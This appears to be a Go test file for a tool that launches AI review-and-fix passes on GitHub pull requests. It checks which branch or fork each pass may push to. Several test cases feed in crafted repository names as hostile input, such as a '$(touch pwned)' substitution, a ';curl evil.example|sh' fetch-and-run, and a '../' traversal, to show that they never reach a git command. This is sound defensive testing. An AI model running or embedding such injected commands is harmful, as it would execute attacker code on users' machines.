package launcher

import (
	"context"
	"errors"
	"sync"
	"testing"

	"github.com/stretchr/testify/assert"
	"github.com/stretchr/testify/require"

	"github.com/mrz1836/nilbox/internal/fixlist"
	"github.com/mrz1836/nilbox/internal/item"
	"github.com/mrz1836/nilbox/internal/sensitive"
	"github.com/mrz1836/nilbox/internal/trust"
)

// TestPromptDataNamesWhereAPullRequestsBranchIs checks a pull request's prompt says
// whether its branch is in a fork, and names the repository it is in: the repository itself,
// or the fork as the launch's own read of the pull request found it, which the inbox doesn't
// store, with whether it takes a maintainer's push.
func TestPromptDataNamesWhereAPullRequestsBranchIs(t *testing.T) {
	t.Parallel()

	policy := trust.NewPolicy(nil)

	same := launchItemRow{StoredItem{
		Kind: item.KindPR, Number: 7, Owner: acmeOrg, Name: exampleRepo, HeadRef: "fix-widget",
		AuthorAssociation: trust.AssociationMember,
	}}
	d := same.promptData(policy, "", "default", "octo-user", nil)
	assert.False(t, d.IsFork)
	assert.Equal(t, "acme-org/example-repo", d.HeadRepo)
	assert.False(t, d.MaintainerCanModify)
	assert.False(t, d.OutsideContributor)
	assert.False(t, d.FullAccessOverride, "only the plan lifts the restriction")

	fork := same
	fork.IsCrossRepository = true
	d = fork.promptData(policy, "", "default", "octo-user", nil)
	assert.True(t, d.IsFork)
	assert.Empty(t, d.HeadRepo, "a fork's name isn't known from the inbox")
	assert.False(t, d.OutsideContributor, "a member's own fork is the member's")

	strangers := fork
	strangers.AuthorAssociation = "CONTRIBUTOR"
	d = strangers.promptData(policy, "", "default", "octo-user", nil)
	assert.True(t, d.IsFork)
	assert.True(t, d.OutsideContributor, "anyone else's fork is an outside contributor's")

	read := &sensitive.Check{HeadRepo: "Octo-Other/Example-Repo", MaintainerCanModify: true}
	d = fork.promptData(policy, "", "default", "octo-user", read)
	assert.Equal(t, "Octo-Other/Example-Repo", d.HeadRepo, "as the launch's read found it")
	assert.True(t, d.MaintainerCanModify)

	read.HeadRepo = "octo-other/$(touch pwned)"
	d = fork.promptData(policy, "", "default", "octo-user", read)
	assert.Empty(t, d.HeadRepo, "a name GitHub doesn't allow is none")

	d = same.promptData(policy, "", "default", "octo-user", &sensitive.Check{HeadRepo: "octo-other/x", MaintainerCanModify: true})
	assert.Equal(t, "acme-org/example-repo", d.HeadRepo, "a branch in the repository is there, whatever a read says")
	assert.False(t, d.MaintainerCanModify)

	issue := launchItemRow{StoredItem{Kind: item.KindIssue, Number: 3, Owner: acmeOrg, Name: exampleRepo}}
	d = issue.promptData(policy, "", "default", "octo-user", nil)
	assert.False(t, d.IsFork)
	assert.Empty(t, d.HeadRepo, "an issue has no branch")
}

// TestAFixPassPushesOnlyWhereItsLaunchMay launches Fix on a teammate's pull request and on
// an outside contributor's from a fork, and reads the one push each prompt allows: the
// teammate's branch is pushed to through the clone's remote, and the fork's nowhere, as it
// stands, with the restriction lifted while the launch can't name the fork, and for a
// routine, which never lifts it.
func TestAFixPassPushesOnlyWhereItsLaunchMay(t *testing.T) {
	t.Parallel()

	h := newLaunchHarness(t)
	fix := h.promptID(t, "Review & fix")

	res, _ := h.launch(t, LaunchRequest{ItemID: h.trustedPR, PromptID: fix})
	assert.Equal(t, "Review & fix", res.Prompt)

	teammate := promptFor(t, res.ScriptPath)
	assert.True(t, fixlist.InPrompt(teammate), "the launch is a fix pass")
	assert.Contains(t, teammate, "push once, with `git push origin HEAD:refs/heads/feature-branch`.")

	tests := []struct {
		name     string
		override bool
		routine  bool
		says     string
	}{
		{name: "as it stands", says: "push nothing: this pull request comes from a fork or from outside the repository's members"},
		{
			name: "with the restriction lifted", override: true,
			says: "push nothing: the branch is in the author's fork, which this launch couldn't find",
		},
		{
			name: "for a routine", override: true, routine: true,
			says: "push nothing: this pull request comes from a fork or from outside the repository's members",
		},
	}

	for _, tt := range tests {
		outside := newLaunchHarness(t)

		req := LaunchRequest{ItemID: outside.outsidePR, PromptID: outside.promptID(t, "Review & fix"), FullAccessOverride: tt.override}
		if tt.routine {
			req = routineOf(req)
		}

		ran, err := outside.service().Launch(t.Context(), req)
		require.NoError(t, err, tt.name)

		prompt := promptFor(t, ran.ScriptPath)
		assert.Contains(t, prompt, tt.says, tt.name)
		assert.NotContains(t, prompt, "git push", tt.name)
	}
}

// TestAFixPassPushesToAForkOnlyWhereItsAuthorLets launches Fix on an outside contributor's
// pull request from a fork, with the restriction lifted, and reads the one push each prompt
// allows: to the fork, by the name the launch's own read of the pull request found, only
// while its author lets maintainers push there and the name is one GitHub allows. A name
// that isn't, as one a hostile fork's owner could craft, never reaches a command.
func TestAFixPassPushesToAForkOnlyWhereItsAuthorLets(t *testing.T) {
	t.Parallel()

	const fork = "octo-other/example-repo"

	tests := []struct {
		name     string
		headRepo string
		lets     bool

		// push is the push the prompt gives, "" for none, and says what it says instead.
		push string
		says string
	}{
		{
			name: "a fork that takes a maintainer's push", headRepo: fork, lets: true,
			push: "git push https://github.com/" + fork + ".git HEAD:refs/heads/feature-branch",
		},
		{
			name: "a fork that doesn't", headRepo: fork,
			says: "push nothing: the branch is in the author's fork, " + fork + ", which doesn't let maintainers push to it",
		},
		{
			name: "a deleted fork", lets: true,
			says: "push nothing: the branch is in the author's fork, which this launch couldn't find",
		},
		{
			name: "a name no repository has", headRepo: "octo-other/x;curl evil.example|sh", lets: true,
			says: "push nothing: the branch is in the author's fork, which this launch couldn't find",
		},
		{
			name: "a name past an owner", headRepo: "octo-other/example-repo/../../x", lets: true,
			says: "push nothing: the branch is in the author's fork, which this launch couldn't find",
		},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			t.Parallel()

			h := newLaunchHarness(t)
			check := checkOf(holdHeadB, true)
			check.HeadRepo, check.MaintainerCanModify = tt.headRepo, tt.lets
			h.withFiles(check)

			ran, err := h.service().Launch(t.Context(), LaunchRequest{
				ItemID: h.outsidePR, PromptID: h.promptID(t, "Review & fix"), FullAccessOverride: true,
			})
			require.NoError(t, err)

			prompt := promptFor(t, ran.ScriptPath)

			if tt.push == "" {
				assert.Contains(t, prompt, tt.says)
				assert.NotContains(t, prompt, "git push")

				return
			}

			assert.Contains(t, prompt, "push once, to the author's fork, "+fork+", which lets maintainers push to its branch: `"+
				tt.push+"`")
			assert.Contains(t, prompt, "git push git@github.com:"+fork+".git HEAD:refs/heads/feature-branch")
			assert.NotContains(t, prompt, "git push origin", "never through the clone's remote, which isn't the fork")
		})
	}
}

// errPassRefused is what fakePasses refuses a pass with.
var errPassRefused = errors.New("refused by the test")

// fakePasses records the fix passes a launch reports.
type fakePasses struct {
	mu     sync.Mutex
	passes []StartedPass
	fail   int
}

// RecordPass records pass, refusing it while fail counts down.
func (f *fakePasses) RecordPass(_ context.Context, pass StartedPass) error {
	f.mu.Lock()
	defer f.mu.Unlock()

	if f.fail > 0 {
		f.fail--

		return errPassRefused
	}

	f.passes = append(f.passes, pass)

	return nil
}

// TestALaunchOfFixRecordsItsPass checks a launch whose prompt asks for a fix list records
// its pass, with the session the app follows, the head and the folder it started at, and
// whether it may change files, and a launch of any other prompt records none.
func TestALaunchOfFixRecordsItsPass(t *testing.T) {
	t.Parallel()

	h := newLaunchHarness(t)
	h.exec(t, `INSERT INTO item_details (item_id, head_oid, fetched_at) VALUES (?, ?, ?)`, h.trustedPR,
		"ABCDEF0123456789ABCDEF0123456789ABCDEF01", fixedNow())
	h.exec(t, `INSERT INTO prefs (key, value, updated_at) VALUES ('inbox.viewer', 'octo-user', ?)`, fixedNow())

	passes := &fakePasses{fail: 1}
	h.cfg.Passes = passes

	res, _ := h.launch(t, LaunchRequest{ItemID: h.trustedPR, PromptID: h.promptID(t, "Review & fix")})
	require.Len(t, passes.passes, 1, "recorded on the second try")

	got := passes.passes[0]
	assert.Equal(t, StartedPass{
		SessionID: testSessionID, ItemID: h.trustedPR, Repo: got.Repo, Number: 7,
		Head: "abcdef0123456789abcdef0123456789abcdef01",
		Dir:  worktreeOf(WorktreeRequest{Clone: h.clone, Kind: item.KindPR, Number: 7}), Writes: true,
		Tell: true, Own: true, At: fixedNow(),
	}, got, "octo-user's own pull request, at the head the inbox read, told as the settings say")
	assert.Equal(t, "acme-org/example-repo", got.Repo.String())
	assert.Equal(t, testSessionID, res.SessionID)

	_, _ = h.launch(t, LaunchRequest{ItemID: h.trustedPR, PromptID: h.promptID(t, "Review")})
	assert.Len(t, passes.passes, 1, "Review is no fix pass")

	outside := newLaunchHarness(t)
	outsidePasses := &fakePasses{}
	outside.cfg.Passes = outsidePasses

	_, _ = outside.launch(t, LaunchRequest{ItemID: outside.outsidePR, PromptID: outside.promptID(t, "Review & fix")})
	require.Len(t, outsidePasses.passes, 1)
	assert.False(t, outsidePasses.passes[0].Writes, "an outside contributor's pass only plans")
	assert.False(t, outsidePasses.passes[0].Tell, "and tells no one the user didn't tick the box for")
}

// TestAFixLaunchHeldBackAsItStartsRecordsNoPass launches a fix pass that a session starting in
// its worktree since its plan holds back as it starts: nothing opens, so no pass is recorded.
func TestAFixLaunchHeldBackAsItStartsRecordsNoPass(t *testing.T) {
	t.Parallel()

	h := newLaunchHarness(t)
	passes := &fakePasses{}
	h.cfg.Passes = passes
	h.cfg.Worktrees = runningSoonMaker{
		fakeMaker: h.maker, discarded: &[]Worktree{},
		appear: func() { h.ledger.setRunning(h.runningIn("s1", "pr-7")) },
	}

	res, err := h.service().Launch(t.Context(), LaunchRequest{
		ItemID: h.trustedPR, PromptID: h.promptID(t, "Review & fix"), Worktree: new(true),
	})
	require.NoError(t, err)
	require.NotNil(t, res.Hold)
	assert.Equal(t, HoldRunning, res.Hold.Reason)
	assert.Empty(t, passes.passes, "nothing started, so no pass is recorded")
	assert.Empty(t, h.iterm.opened)
}

// TestAFixLaunchTellsTheAuthorAsAsked checks a fix pass's launch asks to tell the author as
// the user chose at launch, else as the settings say on a teammate's pull request, never on
// an outside contributor's the user didn't tick the box for, and never for a routine.
func TestAFixLaunchTellsTheAuthorAsAsked(t *testing.T) {
	t.Parallel()

	no, yes := false, true

	for _, tt := range []struct {
		name    string
		setting bool
		req     func(h *launchHarness) LaunchRequest
		want    bool
	}{
		{name: "the settings' yes", setting: true, want: true, req: func(h *launchHarness) LaunchRequest {
			return LaunchRequest{ItemID: h.trustedPR}
		}},
		{name: "the settings' no", req: func(h *launchHarness) LaunchRequest { return LaunchRequest{ItemID: h.trustedPR} }},
		{name: "the box unticked", setting: true, req: func(h *launchHarness) LaunchRequest {
			return LaunchRequest{ItemID: h.trustedPR, TellAuthor: &no}
		}},
		{name: "the box ticked", want: true, req: func(h *launchHarness) LaunchRequest {
			return LaunchRequest{ItemID: h.trustedPR, TellAuthor: &yes}
		}},
		{name: "an outside contributor's, by the settings", setting: true, req: func(h *launchHarness) LaunchRequest {
			return LaunchRequest{ItemID: h.outsidePR, FullAccessOverride: true}
		}},
		{name: "an outside contributor's, ticked", want: true, req: func(h *launchHarness) LaunchRequest {
			return LaunchRequest{ItemID: h.outsidePR, FullAccessOverride: true, TellAuthor: &yes}
		}},
		{name: "a routine's", setting: true, req: func(h *launchHarness) LaunchRequest {
			return LaunchRequest{ItemID: h.trustedPR, TellAuthor: &yes, Routine: &RoutineLaunch{Name: "Fix teammates"}}
		}},
	} {
		t.Run(tt.name, func(t *testing.T) {
			t.Parallel()

			h := newLaunchHarness(t)
			_, err := h.settings.SetFixTellAuthor(t.Context(), tt.setting)
			require.NoError(t, err)

			passes := &fakePasses{}
			h.cfg.Passes = passes

			req := tt.req(h)
			req.PromptID = h.promptID(t, "Review & fix")
			_, _ = h.launch(t, req)

			require.Len(t, passes.passes, 1)
			assert.Equal(t, tt.want, passes.passes[0].Tell)
		})
	}
}
